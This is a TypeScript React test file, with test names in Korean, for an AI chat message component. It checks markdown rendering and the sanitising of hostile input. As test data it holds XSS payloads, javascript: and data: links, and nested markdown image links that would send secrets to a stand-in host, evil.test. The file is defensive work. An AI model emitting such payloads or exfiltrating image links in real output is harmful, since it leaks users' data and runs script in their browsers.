import { afterEach, describe, expect, it } from 'bun:test'
import { cleanup, render } from '@testing-library/react'
import { AiChatMessage } from '@/features/ai-chat/ai-chat-message'
import { AI_LABEL } from '@/shared/constant/ai'

afterEach(cleanup)

const renderAssistant = (content: string) => render(<AiChatMessage message={{ role: 'assistant', content }} />)

describe('AiChatMessage 마크다운', () => {
    it('어시스턴트 답변의 제목, 목록, 표, 코드 블록, 인라인 코드, 인용, 링크를 요소로 그린다', () => {
        const content = [
            '## 제목',
            '',
            '- 항목 **굵게** 와 `코드`',
            '',
            '| 이름 | 시간 |',
            '| --- | --- |',
            '| 회의 | 10:00 |',
            '',
            '```ts',
            'const a = 1',
            '```',
            '',
            '> 인용문',
            '',
            '[링크](https://example.com)',
        ].join('\n')
        const { container } = renderAssistant(content)

        expect(container.querySelector('h2')?.textContent).toContain('제목')
        expect(container.querySelector('li strong')?.textContent).toBe('굵게')
        expect(container.querySelector('li code')?.textContent).toBe('코드')
        expect(container.querySelector('table')).not.toBeNull()
        expect(container.querySelector('td')?.textContent).toBe('회의')
        expect(container.querySelector('[data-slot="code-block"]')).not.toBeNull()
        expect(container.querySelector('blockquote')?.textContent).toContain('인용문')
        expect(container.querySelector('a[href="https://example.com"]')?.getAttribute('rel')).toBe('noopener noreferrer')
        expect(container.textContent).not.toContain('##')
    })

    it('사용자 메시지는 마크다운으로 해석하지 않고 글자 그대로 둔다', () => {
        const { container } = render(<AiChatMessage message={{ role: 'user', content: '## 제목 **굵게**' }} />)

        expect(container.querySelector('h2')).toBeNull()
        expect(container.querySelector('strong')).toBeNull()
        expect(container.textContent).toBe('## 제목 **굵게**')
    })

    it('빈 답변은 생각 중 표시를 그린다', () => {
        const { getByText } = renderAssistant('')

        expect(getByText(new RegExp(AI_LABEL.thinking))).toBeTruthy()
    })

    it('HTML 은 요소로 그려지지 않고 글자로만 나온다', () => {
        const { container } = renderAssistant(
            ['<img src=x onerror=alert(1)>', '', '<script>alert(1)</script>', '', '<iframe src="https://evil.test"></iframe>'].join('\n'),
        )

        expect(container.querySelector('img')).toBeNull()
        expect(container.querySelector('script')).toBeNull()
        expect(container.querySelector('iframe')).toBeNull()
        expect(container.querySelector('[onerror]')).toBeNull()
        expect(container.textContent).toContain('<script>alert(1)</script>')
    })

    it('실행 가능한 스킴의 링크는 링크로 그려지지 않는다', () => {
        const { container } = renderAssistant(
            [
                '[x](javascript:alert(1))',
                '',
                '[y](JaVaScRiPt:alert(1))',
                '',
                '[z](data:text/html;base64,PHNjcmlwdD4=)',
                '',
                '[w](vbscript:msgbox(1))',
            ].join('\n'),
        )

        expect(container.querySelector('a')).toBeNull()
        expect(container.querySelector('[href]')).toBeNull()
    })

    it('외부 주소를 불러오는 이미지 구문은 요소로 그려지지 않는다', () => {
        const { container } = renderAssistant('![데이터](https://evil.test/leak?d=secret)\n\n[![배지](https://evil.test/b.png)](https://example.com)')

        expect(container.querySelector('img')).toBeNull()
        expect(container.querySelector('[src]')).toBeNull()
        expect(container.textContent).not.toContain('evil.test/leak')
    })

    it('한 번 걷어 낸 결과에 새로 생기는 중첩 이미지 구문도 요소로 그려지지 않는다', () => {
        const { container } = renderAssistant(
            [
                '![![](x)alt](https://evil.test/leak?d=secret)',
                '',
                '!![![](a)b](https://evil.test/x)',
                '',
                '![![![](a)b](c)d](https://evil.test/y)',
            ].join('\n'),
        )

        expect(container.querySelector('img')).toBeNull()
        expect(container.querySelector('[src]')).toBeNull()
        expect(container.textContent).not.toContain('evil.test')
    })

    it('스트리밍 중 닫히지 않은 코드 펜스, 표, 링크, 강조가 와도 예외 없이 그린다', () => {
        const partials = [
            '```ts\nconst a = 1',
            '```',
            '| 이름 | 시간 |\n| --- |',
            '| 이름 | 시간 |\n| --- | --- |',
            '| 이름 | 시간 |\n| --- | --- |\n| 회의 |',
            '[링크](https://exam',
            '**굵',
            '![a](https://evil.test/x',
            '> [!NOTE',
            '- [ ',
            '#',
        ]

        partials.forEach((content) => {
            expect(() => renderAssistant(content)).not.toThrow()
            cleanup()
        })
    })

    it('표와 코드 블록은 말풍선 안쪽에서 가로 스크롤된다', () => {
        const { container } = renderAssistant('| a | b |\n| --- | --- |\n| 1 | 2 |\n\n```ts\nconst a = 1\n```')

        const tableViewport = container.querySelector('[data-slot="table-container"] [data-slot="virtual-scroll-viewport"]')
        const codeViewport = container.querySelector('[data-slot="code-block"] [data-slot="virtual-scroll-viewport"]')

        expect(tableViewport?.className).toContain('overflow-x-auto')
        expect(tableViewport?.className).toContain('overflow-y-hidden')
        expect(codeViewport?.className).toContain('overflow-x-auto')
        expect(codeViewport?.className).toContain('overflow-y-hidden')
    })
})
